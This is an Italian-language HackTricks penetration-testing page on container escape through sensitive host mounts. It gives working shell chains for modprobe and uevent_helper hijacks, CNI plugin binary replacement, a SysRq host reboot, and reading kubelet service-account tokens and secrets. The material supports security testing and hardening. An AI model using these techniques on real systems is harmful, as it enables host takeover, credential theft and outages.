# <span class="translation-source-anchor" id="sensitive-host-mounts"></span>Mount host sensibili

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

I mount host sono una delle superfici pratiche più importanti per evadere dai container, perché spesso annullano l’isolamento accuratamente predisposto della vista dei processi, ripristinando la visibilità diretta delle risorse host. I casi pericolosi non si limitano a `/`. I bind mount di `/proc`, `/sys`, `/var`, dei socket di runtime, dello stato gestito da kubelet o di percorsi relativi ai dispositivi possono esporre controlli del kernel, credenziali, filesystem di container adiacenti e interfacce di gestione del runtime.

Questa pagina è separata dalle singole pagine sulle protezioni perché il modello di abuso coinvolge più ambiti. Un mount host scrivibile è pericoloso in parte a causa dei namespace di mount, in parte dei namespace utente, in parte della copertura di AppArmor o SELinux e in parte dello specifico percorso host esposto. Considerarlo un argomento a sé rende molto più semplice ragionare sulla superficie di attacco.

Confronta inoltre una directory host scrivibile con il percorso corrispondente all’interno di ciascun container. Se è montata sopra una directory contenente script di avvio eseguibili, un utente host con privilegi inferiori potrebbe inserire codice che l’entrypoint di un container con privilegi superiori caricherà al successivo riavvio. Verifica l’origine e la destinazione esatte del bind, i permessi di scrittura e attraversamento della directory, il ciclo dell’entrypoint e il requisito che il file sia eseguibile, l’UID di runtime e un effettivo evento di riavvio. L’UID 0 del container non corrisponde automaticamente all’UID 0 dell’host: l’effetto sull’host dipende dalla mappatura del namespace utente e dalle policy di mount. L’analisi passiva dovrebbe riportare percorsi e permessi senza scrivere script né riavviare il carico di lavoro.

Un container Linux può trovarsi all’interno di una VM di gestione che condivide parte del filesystem di un host Windows distinto. Le [cartelle condivise di VirtualBox](https://docs.oracle.com/en/virtualization/virtualbox/7.1/user/guestadditions.html) sono un modo per rendere visibili in un guest i file dell’host, ma l’utente root di quella VM mantiene un’identità distinta da quella di un amministratore Windows. Se la condivisione espone la chiave privata SSH leggibile di un utente, considerala un possibile indizio relativo a una credenziale: verifica il mount effettivo basato sull’host, la proprietà e i permessi di accesso della chiave, l’account corrispondente, e la policy **effettiva** delle chiavi autorizzate del server SSH di Windows prima di concludere che consenta l’accesso all’host. Le versioni moderne di [OpenSSH per Windows](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_keymanagement) usano comunemente un file separato, `administrators_authorized_keys`, per gli account amministratore. Non includere i contenuti delle chiavi private nell’output delle enumerazioni di routine; per un triage passivo bastano i metadati del mount e del percorso della chiave.

## <span class="translation-source-anchor" id="proc-exposure"></span>Esposizione di `/proc`

procfs contiene sia informazioni ordinarie sui processi sia interfacce di controllo del kernel ad alto impatto. Un bind mount come `-v /proc:/host/proc` o una vista del container che espone voci proc inaspettatamente scrivibili può quindi causare divulgazione di informazioni, negazione del servizio o esecuzione diretta di codice sull’host.

I percorsi procfs di maggior valore includono:

- `/proc/sys/kernel/core_pattern`
- `/proc/sys/kernel/modprobe`
- `/proc/sys/vm/panic_on_oom`
- `/proc/sys/fs/binfmt_misc/` (in particolare `register` e `status`)
- `/proc/config.gz`
- `/proc/sysrq-trigger`
- `/proc/kmsg`
- `/proc/kallsyms`
- `/proc/[pid]/mem`
- `/proc/kcore`
- `/proc/sched_debug`
- `/proc/[pid]/mountinfo`

### <span class="translation-source-anchor" id="abuse"></span>Sfruttare

Inizia controllando quali voci procfs di maggior valore sono visibili o scrivibili:

```bash
for p in \
  /proc/sys/kernel/core_pattern \
  /proc/sys/kernel/modprobe \
  /proc/sys/fs/binfmt_misc/status \
  /proc/sys/fs/binfmt_misc/register \
  /proc/sysrq-trigger \
  /proc/kmsg \
  /proc/kallsyms \
  /proc/kcore \
  /proc/sched_debug \
  /proc/1/mountinfo \
  /proc/config.gz; do
  [ -e "$p" ] && ls -l "$p"
done
```

Questi percorsi sono interessanti per ragioni diverse. `core_pattern`, `modprobe` e `binfmt_misc` possono diventare vettori di esecuzione di codice sull’host se sono scrivibili. `kallsyms`, `kmsg`, `kcore` e `config.gz` sono potenti fonti di ricognizione per lo sfruttamento del kernel. `sched_debug` e `mountinfo` rivelano informazioni sui processi, sui cgroup e sul filesystem che possono aiutare a ricostruire la struttura dell’host dall’interno del container.

Il valore pratico di ciascun percorso è diverso; trattarli tutti come se avessero lo stesso impatto rende più difficile la valutazione:

- `/proc/sys/kernel/core_pattern`
  Se è scrivibile, questo è uno dei percorsi procfs a più alto impatto, perché dopo un arresto anomalo il kernel esegue un gestore tramite pipe. Un container che può impostare `core_pattern` in modo che punti a un payload archiviato nel suo overlay o in un percorso montato dell’host può spesso ottenere l’esecuzione di codice sull’host. Vedi anche [read-only-paths.md](protections/read-only-paths.md) per un esempio dedicato.
- `/proc/sys/kernel/modprobe`
  Questo percorso controlla l’helper in spazio utente che il kernel usa quando deve invocare la logica di caricamento dei moduli. Se è scrivibile dal container e viene interpretato nel contesto dell’host, può diventare un altro vettore di esecuzione di codice sull’host. È particolarmente interessante se combinato con un modo per attivare il percorso dell’helper.
- `/proc/sys/vm/panic_on_oom`
  Di solito non è un vettore di evasione efficace, ma può trasformare la pressione sulla memoria in un’interruzione del servizio a livello di host, convertendo le condizioni OOM in un kernel panic.
- `/proc/sys/fs/binfmt_misc`
  Se l’interfaccia di registrazione è scrivibile, l’aggressore può registrare un gestore per un valore magico a scelta e ottenere l’esecuzione nel contesto dell’host quando viene eseguito un file corrispondente.
- `/proc/config.gz`
  Utile per valutare le vulnerabilità del kernel. Aiuta a determinare quali sottosistemi, mitigazioni e funzionalità facoltative del kernel sono abilitati, senza bisogno dei metadati dei pacchetti dell’host.
- `/proc/sysrq-trigger`
  È principalmente un vettore di denial of service, ma molto grave. Può riavviare, mandare in panic o compromettere immediatamente l’host in altri modi.
- `/proc/kmsg`
  Rende visibili i messaggi del ring buffer del kernel. È utile per identificare l’host, analizzare gli arresti anomali e, in alcuni ambienti, divulgare informazioni utili allo sfruttamento del kernel.
- `/proc/kallsyms`
  È prezioso quando è leggibile, perché espone informazioni sui simboli esportati del kernel e può aiutare a eludere le ipotesi di randomizzazione degli indirizzi durante lo sviluppo di exploit per il kernel.
- `/proc/[pid]/mem`
  È un’interfaccia diretta alla memoria dei processi. Se il processo di destinazione è raggiungibile e sono soddisfatte le condizioni necessarie simili a quelle di ptrace, può consentire di leggere o modificare la memoria di un altro processo. L’impatto realistico dipende molto dalle credenziali, da `hidepid`, da Yama e dalle restrizioni di ptrace; è quindi un vettore potente, ma soggetto a condizioni.
- `/proc/kcore`
  Espone una vista della memoria di sistema simile a un’immagine core. Il file è enorme e poco pratico da usare, ma se è leggibile in misura significativa indica che la memoria dell’host è esposta in modo grave.
- `/dev/kmem` e `/dev/mem`
  Sono interfacce di **dispositivo** per l’accesso diretto alla memoria, storicamente ad alto impatto, non file procfs. Su molti sistemi moderni sono assenti o fortemente limitati, ma un container in grado di aprire una copia montata dall’host dovrebbe considerare critica questa esposizione. Esaminali insieme agli altri mount sensibili di `/dev`, invece di cercare i percorsi inesistenti `/proc/kmem` o `/proc/mem`.
- `/proc/sched_debug`
  Rivela informazioni sulla pianificazione e sui task che possono esporre le identità dei processi dell’host, anche quando le altre viste dei processi appaiono più limitate del previsto.
- `/proc/[pid]/mountinfo`
  È estremamente utile per ricostruire dove si trova davvero il container sull’host, quali percorsi sono supportati da overlay e se un mount scrivibile corrisponde a contenuti dell’host o soltanto al livello del container.

Se `/proc/[pid]/mountinfo` o i dettagli di overlay sono leggibili, usali per risalire al percorso host del filesystem del container:

```bash
cat /proc/self/mountinfo | head -n 50
mount | grep overlay
```

Questi comandi sono utili perché diversi metodi per eseguire codice sull’host richiedono di convertire un percorso interno al container nel percorso corrispondente dal punto di vista dell’host.

### <span class="translation-source-anchor" id="example-preparing-a-modprobe-helper-path"></span>Esempio: preparare il percorso di un helper `modprobe`

Se `/proc/sys/kernel/modprobe` è scrivibile dal container e il percorso dell’helper viene interpretato nel contesto dell’host, è possibile reindirizzarlo a un payload controllato da un attaccante. La directory upper dell’overlay deve essere risolvibile dall’host e l’output di prova deve essere scritto di nuovo nello stesso layer del container visibile dall’host, se il container non monta anche `/tmp` dell’host:

```bash
[ -w /proc/sys/kernel/modprobe ] || exit 1
host_path=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
[ -n "$host_path" ] || exit 1
original_modprobe=$(cat /proc/sys/kernel/modprobe)
cat > /tmp/modprobe-payload <<EOF
#!/bin/sh
id > "$host_path/tmp/modprobe.out"
EOF
chmod +x /tmp/modprobe-payload
echo "$host_path/tmp/modprobe-payload" > /proc/sys/kernel/modprobe
cat /proc/sys/kernel/modprobe
# Run only an authorized, lab-specific helper trigger here.
cat /tmp/modprobe.out
printf '%s\n' "$original_modprobe" > /proc/sys/kernel/modprobe
```

Il trigger esatto dipende dal target e dal comportamento del kernel e, intenzionalmente, non viene ipotizzato. Ripristina il valore originale prima di lasciare il laboratorio. Il punto importante è che un percorso di helper scrivibile può reindirizzare una futura invocazione di un helper del kernel verso contenuti controllati da un attaccante nel percorso dell’host. L’assenza di un `upperdir` nell’overlay, un percorso non risolvibile dall’host, un mount sysctl in sola lettura o un kernel che non invoca mai l’helper selezionato interrompono questa catena.

### <span class="translation-source-anchor" id="full-example-kernel-recon-with-kallsyms-kmsg-and-configgz"></span>Esempio completo: ricognizione del kernel con `kallsyms`, `kmsg` e `config.gz`

Se l’obiettivo è valutare la sfruttabilità anziché ottenere subito una fuga dal container:

```bash
head -n 20 /proc/kallsyms 2>/dev/null
dmesg 2>/dev/null | head -n 50
zcat /proc/config.gz 2>/dev/null | egrep 'IKCONFIG|BPF|USER_NS|SECCOMP|KPROBES' | head -n 50
```

Questi comandi aiutano a capire se sono visibili informazioni utili sui simboli, se i messaggi recenti del kernel rivelano stati interessanti e quali funzionalità o mitigazioni del kernel sono state incluse nella compilazione. Di solito l’impatto non consiste in una fuga diretta, ma può abbreviare notevolmente l’analisi delle vulnerabilità del kernel.

### <span class="translation-source-anchor" id="full-example-sysrq-host-reboot"></span>Esempio completo: riavvio dell’host tramite SysRq

Se `/proc/sysrq-trigger` è scrivibile e raggiunge la vista dell’host:

```bash
echo b > /proc/sysrq-trigger
```

L’effetto è il riavvio immediato dell’host. Non è un esempio sottile, ma dimostra chiaramente che l’esposizione di procfs può essere molto più grave di una divulgazione di informazioni.

## <span class="translation-source-anchor" id="sys-exposure"></span>Esposizione di `/sys`

sysfs espone grandi quantità di informazioni sullo stato del kernel e dei dispositivi. Alcuni percorsi sysfs sono utili soprattutto per il fingerprinting, mentre altri possono influire sull’esecuzione degli helper, sul comportamento dei dispositivi, sulla configurazione dei moduli di sicurezza o sullo stato del firmware.

I percorsi sysfs più rilevanti includono:

- `/sys/kernel/uevent_helper`
- `/sys/class/thermal`
- `/sys/kernel/vmcoreinfo`
- `/sys/kernel/security`
- `/sys/firmware/efi/vars`
- `/sys/firmware/efi/efivars`
- `/sys/kernel/debug`

Questi percorsi sono importanti per motivi diversi. `/sys/class/thermal` può influire sul comportamento della gestione termica e quindi sulla stabilità dell’host negli ambienti esposti in modo inadeguato. `/sys/kernel/vmcoreinfo` può divulgare informazioni sui dump in caso di crash e sul layout del kernel, utili per il fingerprinting dell’host a basso livello. `/sys/kernel/security` è l’interfaccia `securityfs` usata dai Linux Security Modules; un accesso imprevisto può quindi esporre o alterare lo stato relativo al MAC. I percorsi delle variabili EFI possono influire sulle impostazioni di avvio basate sul firmware, rendendoli molto più pericolosi dei normali file di configurazione. `debugfs`, in `/sys/kernel/debug`, è particolarmente pericoloso perché è intenzionalmente un’interfaccia orientata agli sviluppatori, con garanzie di sicurezza molto inferiori rispetto alle API del kernel progettate per gli ambienti di produzione protetti.

Ogni voce sysfs in questo elenco dipende **dal kernel, dalla configurazione e dall’hardware**. Nei nodi virtualizzati attuali spesso sono del tutto assenti `uevent_helper`, le variabili EFI e le voci dei dispositivi termici. Registra un percorso assente come prerequisito non soddisfatto, invece di presumere che un esempio relativo a un altro kernel sia applicabile.

Comandi utili per esaminare questi percorsi:

```bash
find /sys/kernel/security -maxdepth 3 -type f 2>/dev/null | head -n 50
find /sys/kernel/debug -maxdepth 3 -type f 2>/dev/null | head -n 50
find /sys/firmware/efi -maxdepth 3 -type f 2>/dev/null | head -n 50
find /sys/class/thermal -maxdepth 3 -type f 2>/dev/null | head -n 50
cat /sys/kernel/vmcoreinfo 2>/dev/null | head -n 20
```

Ecco cosa rende interessanti questi comandi:

- `/sys/kernel/security` può rivelare se AppArmor, SELinux o un altro LSM è esposto in un modo che avrebbe dovuto essere accessibile solo dall'host.
- `/sys/kernel/debug` è spesso la scoperta più allarmante di questo gruppo. Se `debugfs` è montato ed è leggibile o scrivibile, aspettati un'ampia superficie esposta al kernel, il cui rischio preciso dipende dai nodi di debug abilitati.
- L'esposizione delle variabili EFI è meno comune, ma se presente ha un impatto elevato perché riguarda impostazioni supportate dal firmware, anziché normali file di runtime.
- `/sys/class/thermal` è rilevante soprattutto per la stabilità dell'host e l'interazione con l'hardware, non per una facile evasione tramite shell.
- `/sys/kernel/vmcoreinfo` è soprattutto una fonte per identificare l'host e analizzare gli arresti anomali, utile per comprendere lo stato del kernel a basso livello.

### <span class="translation-source-anchor" id="full-example-uevent_helper"></span>Esempio completo: `uevent_helper`

`/sys/kernel/uevent_helper` dipende dal kernel e dalla configurazione ed è assente su molti sistemi attuali. Se esiste, è scrivibile ed è disponibile un trigger `uevent` utilizzabile, il kernel potrebbe eseguire un helper controllato dall'attaccante. L'output di prova deve usare un percorso visibile sia dalla vista dell'host sia da quella del container:

```bash
[ -w /sys/kernel/uevent_helper ] || exit 1
host_path=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
[ -n "$host_path" ] || exit 1
original_helper=$(cat /sys/kernel/uevent_helper)
cat > /evil-helper <<EOF
#!/bin/sh
id > "$host_path/output"
EOF
chmod +x /evil-helper
echo "$host_path/evil-helper" > /sys/kernel/uevent_helper
# This virtual-device path is a common lab trigger, but is not present everywhere.
uevent_file=/sys/class/mem/null/uevent
if [ ! -w "$uevent_file" ]; then
  printf '%s\n' "$original_helper" > /sys/kernel/uevent_helper
  echo "No writable, pre-approved uevent trigger was found" >&2
  exit 1
fi
echo change > "$uevent_file"
cat /output
printf '%s\n' "$original_helper" > /sys/kernel/uevent_helper
```

Il motivo per cui funziona è che il percorso dell'helper viene interpretato dal punto di vista dell'host. Una volta attivato, l'helper viene eseguito nel contesto dell'host, anziché all'interno del container corrente. `/sys/class/mem/null/uevent` è un trigger concreto sui kernel che lo espongono; altri dispositivi potrebbero esporre i propri file `uevent`, ma non sceglierne uno alla cieca su hardware reale. Ripristina il valore originale prima di lasciare il laboratorio. Non segnalare questa tecnica come disponibile se il file helper o un trigger controllabile sono assenti.

## <span class="translation-source-anchor" id="var-exposure"></span>Esposizione di `/var`

Montare il `/var` dell'host in un container è spesso sottovalutato perché non sembra tanto eclatante quanto montare `/`. In pratica può bastare per raggiungere socket di runtime, directory di snapshot dei container, volumi dei pod gestiti da kubelet, token proiettati degli account di servizio e filesystem di applicazioni adiacenti. Nei nodi moderni, spesso `/var` è il percorso in cui si trova davvero lo stato dei container più interessante dal punto di vista operativo.

### <span class="translation-source-anchor" id="kubernetes-example"></span>Esempio Kubernetes

Un pod con `hostPath: /var` può spesso leggere i token proiettati di altri pod e il contenuto degli snapshot overlay:

```bash
find /host-var/ -type f -iname '*.env*' 2>/dev/null
find /host-var/ -type f -iname '*token*' 2>/dev/null | grep kubernetes.io
cat /host-var/lib/kubelet/pods/<pod-id>/volumes/kubernetes.io~projected/<volume>/token 2>/dev/null
```

Questi comandi sono utili perché permettono di capire se il mount espone solo dati applicativi irrilevanti o credenziali del cluster ad alto impatto. Un token leggibile di un account di servizio può trasformare immediatamente l'esecuzione di codice locale in un accesso all'API di Kubernetes.

Se il token è presente, verifica a quali risorse consente l'accesso, invece di fermarti alla sua individuazione:

```bash
TOKEN=$(cat /host-var/lib/kubelet/pods/<pod-id>/volumes/kubernetes.io~projected/<volume>/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api
```

L'impatto potrebbe essere molto più ampio del semplice accesso al nodo locale. Un token con autorizzazioni RBAC estese può trasformare un `/var` montato in una compromissione dell'intero cluster.

### <span class="translation-source-anchor" id="docker-and-containerd-example"></span>Esempio Docker e containerd

Sugli host Docker, i dati pertinenti si trovano spesso in `/var/lib/docker`, mentre sui nodi Kubernetes basati su containerd possono trovarsi in `/var/lib/containerd` o in percorsi specifici del gestore degli snapshot:

```bash
docker info 2>/dev/null | grep -i 'docker root\\|storage driver'
find /host-var/lib -maxdepth 5 -type f -iname '*.env*' 2>/dev/null | head -n 50
find /host-var/lib -maxdepth 8 -type f -iname 'index.html' 2>/dev/null | head -n 50
```

Se il `/var` montato espone contenuti scrivibili degli snapshot di un altro workload, l'attaccante potrebbe riuscire a modificare i file dell'applicazione, inserire contenuti web o cambiare gli script di avvio senza toccare la configurazione del container corrente.

Su un **workload di laboratorio sacrificabile**, i contenuti scrivibili degli snapshot possono dimostrare la manomissione dell'applicazione, il recupero di segreti o il movimento laterale. Prima individua lo snapshot esatto associato all'ID del container di runtime e non modificare mai uno snapshot estraneo o di produzione:

```bash
echo '<html><body>pwned</body></html>' > /host-var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/<id>/fs/usr/share/nginx/html/index2.html 2>/dev/null
grep -Rni 'JWT_SECRET\\|TOKEN\\|PASSWORD' /host-var/lib 2>/dev/null | head -n 50
find /host-var/lib -type f \( -path '*/.ssh/*' -o -path '*/authorized_keys' \) 2>/dev/null | head -n 20
```

Questi comandi sono utili perché mostrano le tre principali categorie di impatto di un `/var` montato: manomissione delle applicazioni, recupero di segreti e movimento laterale verso workload vicini.

Le scritture dirette negli snapshot aggirano la normale gestione dello stato del runtime e possono danneggiare il container o distruggere prove. La ricognizione in sola lettura è stata riprodotta localmente su Docker `overlay2`: un contrassegno scritto in un container temporaneo adiacente è comparso sotto `/var/lib/docker/overlay2/<id>/diff/`. Limita le modifiche effettive agli snapshot a un container temporaneo creato appositamente per quel test.

## <span class="translation-source-anchor" id="kubelet-state-plugins-and-cni-paths"></span>Stato di kubelet, plugin e percorsi CNI

Un mount di `/var/lib/kubelet`, `/opt/cni/bin` o `/etc/cni/net.d` è spesso esposto tramite DaemonSet privilegiati, agenti CNI, plugin CSI per nodi, operatori GPU e helper di archiviazione. È facile liquidare questi mount come «infrastruttura del nodo», ma si trovano direttamente nel percorso di esecuzione dei nuovi pod e spesso contengono credenziali di kubelet, secret proiettati, socket di registrazione e binari eseguibili dei plugin lato host.

Gli obiettivi di maggior valore includono:

- `/var/lib/kubelet/pki`
- `/var/lib/kubelet/pods`
- `/var/lib/kubelet/device-plugins/kubelet.sock`
- `/var/lib/kubelet/pod-resources/kubelet.sock`
- `/var/lib/kubelet/plugins`
- `/var/lib/kubelet/plugins_registry`
- `/opt/cni/bin`
- `/etc/cni/net.d`

Comandi utili per la verifica:

```bash
find /host-var/lib/kubelet -maxdepth 3 \( -type f -o -type s \) 2>/dev/null | \
  egrep 'pki|pods/.*/token|device-plugins|pod-resources|plugins(_registry)?' | head -n 100
ls -ld /host/opt/cni/bin /host/etc/cni/net.d 2>/dev/null
find /host/opt/cni/bin -maxdepth 1 -type f -perm /111 2>/dev/null
grep -RniE 'type|ipam|delegate' /host/etc/cni/net.d 2>/dev/null | head -n 50
```

Perché questi percorsi sono importanti:

- `/var/lib/kubelet/pki` può esporre certificati client di kubelet e altre credenziali locali del nodo, che talvolta possono essere riutilizzate contro il server API o endpoint TLS esposti da kubelet, a seconda dell'architettura del cluster.<sup>[[1]](#references)</sup>
- `/var/lib/kubelet/pods` contiene spesso token degli account di servizio proiettati e Secret montati per i pod adiacenti sullo stesso nodo.
- `/var/lib/kubelet/pod-resources/kubelet.sock` è soprattutto una superficie di ricognizione, ma molto utile: rivela quali pod e container utilizzano attualmente GPU, hugepage, dispositivi SR-IOV e altre risorse locali del nodo scarse.<sup>[[1]](#references)</sup>
- `/var/lib/kubelet/device-plugins`, `/var/lib/kubelet/plugins` e `/var/lib/kubelet/plugins_registry` rivelano quali plugin CSI, DRA e per dispositivi sono installati e con quali socket è previsto che comunichi kubelet. Se queste directory sono scrivibili, anziché soltanto leggibili, il problema diventa molto più grave.<sup>[[1]](#references)</sup>
- `/opt/cni/bin` e `/etc/cni/net.d` si trovano direttamente nel percorso di configurazione della rete dei pod. L'accesso in scrittura in questi punti è spesso una primitiva di esecuzione sull'host differita, non una semplice esposizione della configurazione.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="full-example-writable-optcnibin"></span>Esempio completo: `/opt/cni/bin` scrivibile

Se una directory di binari CNI dell'host è montata in lettura-scrittura, sostituire un plugin può bastare per ottenere l'esecuzione sull'host la volta successiva che kubelet crea una sandbox per un pod su quel nodo:<sup>[[2]](#references)</sup>

```bash
plugin=$(find /host/opt/cni/bin -maxdepth 1 -type f -perm /111 | \
  grep -E '/(bridge|loopback|portmap|calico|flannel|cilium-cni)$' | head -n1)
[ -n "$plugin" ] || exit 1
mv "$plugin" "${plugin}.orig"
cat <<'EOF' > "$plugin"
#!/bin/sh
id > "$(dirname "$0")/.cni-triggered"
exec "$(dirname "$0")/$(basename "$0").orig" "$@"
EOF
chmod +x "$plugin"
echo "wait for the next pod scheduled on this node"
cat "$(dirname "$plugin")/.cni-triggered"
mv "${plugin}.orig" "$plugin"
rm -f "$(dirname "$plugin")/.cni-triggered"
```

Non è immediato quanto montare `docker.sock`, ma è spesso più realistico nei pod infrastrutturali Kubernetes compromessi. Il contrassegno viene scritto accanto al plugin montato, così il container può recuperarlo anche senza un mount della root dell'host o di `/tmp` dell'host. Il wrapper conserva gli argomenti originali e l'input standard, quindi l'esempio ripristina il binario originale. Il punto importante è che il binario modificato viene eseguito in seguito dal flusso di configurazione della rete dell'host, non dal container corrente. Usa solo un nodo temporaneo: un wrapper non valido può impedire ai nuovi pod di ricevere la rete nelle proprie sandbox.

## <span class="translation-source-anchor" id="runtime-sockets"></span>Socket del runtime

I mount sensibili dell'host includono spesso socket del runtime anziché directory complete. Sono così importanti che vale la pena ripeterli esplicitamente qui:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/run/buildkit/buildkitd.sock
/var/run/kubelet.sock
/run/firecracker-containerd.sock
```

Consulta [runtime-api-and-daemon-exposure.md](runtime-api-and-daemon-exposure.md) per i flussi di sfruttamento completi una volta montato uno di questi socket.

Come schema rapido per una prima interazione:

```bash
docker -H unix:///host/run/docker.sock version 2>/dev/null
ctr --address /host/run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///host/var/run/crio/crio.sock ps 2>/dev/null
```

Se una di queste operazioni riesce, il passaggio da «socket montato» ad «avviare un container fratello con privilegi più elevati» è solitamente molto più breve di qualsiasi percorso di evasione dal kernel.

Lo stesso accesso al demone può anche consentire la **persistenza sull'host**. Un container helper con un bind mount scrivibile della root dell'host può ricevere file tramite `docker cp`, quindi usare `docker exec` per collocare una chiave SSH, un'unità di servizio o un altro file di persistenza nel percorso host montato. Il confine di sicurezza è l'autorità del demone di creare il mount dell'host; `docker cp` è solo un passaggio di staging. Dopo l'esposizione di un socket del runtime, verifica sia i container appena creati sia le scritture nei percorsi host di autenticazione o avvio.

## <span class="translation-source-anchor" id="writable-host-path-task-hijack"></span>Dirottamento di attività tramite percorsi host scrivibili

Un mount host scrivibile non deve necessariamente esporre `/` per essere pericoloso. Se il percorso montato contiene script, file di configurazione, hook, plugin o file utilizzati in seguito da un'attività pianificata o da un servizio lato host, il container potrebbe riuscire a modificare ciò che l'host esegue.

Flusso di revisione generico:

```bash
mount | grep -E ' /host|/mnt|/shared|/opt|/var '
find /host /mnt /shared -maxdepth 4 -type f -writable 2>/dev/null | head -n 50
grep -RniE 'cron|systemd|ExecStart|sh |bash |python|backup|hook|plugin' /host /mnt /shared 2>/dev/null | head -n 50
```

Se un processo host utilizza un file scrivibile, durante il test mantieni il payload semplice e osservabile:

```bash
printf '#!/bin/sh\nid >/tmp/host-task-check\n' > /host/path/to/hook.sh
chmod +x /host/path/to/hook.sh
```

L'aspetto interessante è il confine di fiducia: la scrittura avviene dall'interno del container, ma l'esecuzione avviene in seguito nel contesto del servizio host. Questo trasforma un hostPath o bind mount circoscritto in una primitiva di esecuzione ritardata di codice sull'host.

## <span class="translation-source-anchor" id="root-owned-files-on-a-shared-host-path"></span>File di proprietà di root in un percorso host condiviso

Un account del container che può diventare root potrebbe riuscire a collocare un file di proprietà di root in un percorso scrivibile utilizzato anche dall'host. Se l'UID 0 del container corrisponde all'UID 0 dell'host, entrambe le viste fanno riferimento allo stesso file e il mount host consente l'esecuzione SUID, un utente host che può eseguire in quel percorso un eseguibile SUID di proprietà di root può oltrepassare il confine dei privilegi dell'host. Per questo specifico problema di proprietà dei file, il container non deve essere eseguito con `--privileged`. Consulta [le mappature degli spazi dei nomi utente](protections/namespaces/user-namespace.md) e la [discussione su SUID](privileged-containers.md) per le condizioni separate.

Esamina il percorso da **entrambi i lati**: confronta la proprietà e l'identità di un file innocuo, controlla `uid_map` e `gid_map` del container e ispeziona le opzioni di mount e le policy di esecuzione dell'host. Un `rw` lato container senza `nosuid` è solo un indizio: non dimostra la proprietà sull'host, i flag del mount host, l'accesso di un utente host o l'eventuale blocco dell'esecuzione da parte di AppArmor/SELinux. `noexec` limita l'esecuzione nella vista in cui si applica. I tag `shared:` e `master:` in `/proc/self/mountinfo` descrivono la propagazione dei mount, non indicano se i contenuti del file sono condivisi con l'host. Un bind mount potrebbe non avere questi tag. Il riutilizzo delle credenziali che consente l'accesso all'host è un passaggio distinto dal confine dei privilegi relativo ai file condivisi.

Anche lo storage del runtime dell'host può creare un percorso simile, persino senza un bind mount esplicito. [CVE-2021-41091](https://github.com/moby/moby/security/advisories/GHSA-3fwx-pjgw-3558) consentiva a un utente host senza privilegi di attraversare le sottodirectory dei dati Docker ed eseguire file dal filesystem di un container; Moby ha corretto i permessi nella versione 20.10.9 e segnala che i container in esecuzione devono essere riavviati per correggere le relative directory. Esamina i percorsi `overlay2/<id>/merged` montati effettivi e i permessi di ricerca di ciascuna directory padre, quindi verifica se l'UID 0 del container corrisponde all'UID 0 dell'host, se è presente e raggiungibile un eseguibile SetUID realmente di proprietà di root e se la vista dell'host consente l'esecuzione di SetUID. I container rootless o con rimappatura degli user namespace, `nosuid`, `noexec`, `no_new_privs` e le policy MAC possono cambiare il risultato. Una versione del runtime o un percorso attraversabile sono soltanto indizi da approfondire, non prove di esecuzione con privilegi root sull'host; esamina i metadati di mount e file senza eseguire un potenziale eseguibile.

## <span class="translation-source-anchor" id="mount-related-cves"></span>CVE correlate ai mount

I mount dell'host interagiscono anche con le vulnerabilità del runtime. Tra gli esempi recenti più importanti figurano:

- `CVE-2024-21626` in `runc`, in cui un descrittore di file di directory trapelato poteva collocare la directory di lavoro nel filesystem dell'host.
- `CVE-2024-23651`, `CVE-2024-23652` e `CVE-2024-23653` in BuildKit, in cui Dockerfile, frontend e flussi `RUN --mount` malevoli potevano ripristinare l'accesso ai file dell'host, la possibilità di eliminarli o privilegi elevati durante le build.
- `CVE-2024-1753` nei flussi di build di Buildah e Podman, in cui bind mount appositamente creati durante la build potevano esporre `/` in lettura e scrittura.
- `CVE-2025-47290` in `containerd` 2.1.0, in cui una condizione TOCTOU durante l'estrazione dell'immagine poteva consentire a un'immagine appositamente creata di modificare il filesystem dell'host durante il pull.

Queste CVE sono rilevanti in questo contesto perché dimostrano che la gestione dei mount non dipende soltanto dalla configurazione dell'operatore. Anche il runtime stesso può introdurre condizioni di evasione basate sui mount.

## <span class="translation-source-anchor" id="checks"></span>Verifiche

Usa questi comandi per individuare rapidamente le esposizioni dei mount più critiche:

```bash
mount
find / -maxdepth 3 \( -path '/host*' -o -path '/mnt*' -o -path '/rootfs*' \) -type d 2>/dev/null | head -n 100
find / -maxdepth 4 -type s \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
find /host-var/lib/kubelet -maxdepth 3 \( -type f -o -type s \) 2>/dev/null | egrep 'pki|token|device-plugins|pod-resources|plugins(_registry)?' | head -n 100
ls -ld /host/opt/cni/bin /host/etc/cni/net.d 2>/dev/null
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50
```

Ecco cosa è interessante:

- La root dell'host, `/proc`, `/sys`, `/var` e i socket del runtime sono tutti riscontri ad alta priorità.
- Le voci di proc/sys scrivibili spesso indicano che il mount espone controlli del kernel globali per l'host, anziché una vista sicura del container.
- I percorsi `/var` montati richiedono di esaminare le credenziali e i workload adiacenti, non soltanto il filesystem.
- Le directory di stato di Kubelet e i percorsi CNI/plugin meritano la stessa priorità dei socket del runtime, perché spesso si trovano direttamente sul percorso di creazione dei pod e distribuzione delle credenziali del nodo.

## <span class="translation-source-anchor" id="local-validation-status"></span>Stato della convalida locale

Le catene pratiche illustrate in questa pagina sono state verificate su un nodo minikube Linux locale. La convalida ha riprodotto:

- accesso in lettura e scrittura tramite un hostPath temporaneo scrivibile
- individuazione dei token ServiceAccount proiettati e dei Secret montati tramite `/var/lib/kubelet/pods`
- autenticazione riuscita all'API Kubernetes con un token attivo recuperato da tale stato di Kubelet montato
- individuazione in sola lettura di un filesystem `overlay2` Docker adiacente tramite `/var` montato
- creazione tramite l'API Docker di un container fratello con un bind dell'host in sola lettura, usando un `docker.sock` montato
- esecuzione ritardata sull’host tramite un hook temporaneo utilizzato dall’host
- una simulazione del wrapper CNI che preservava gli argomenti, l’input standard e l’esecuzione del plugin originale

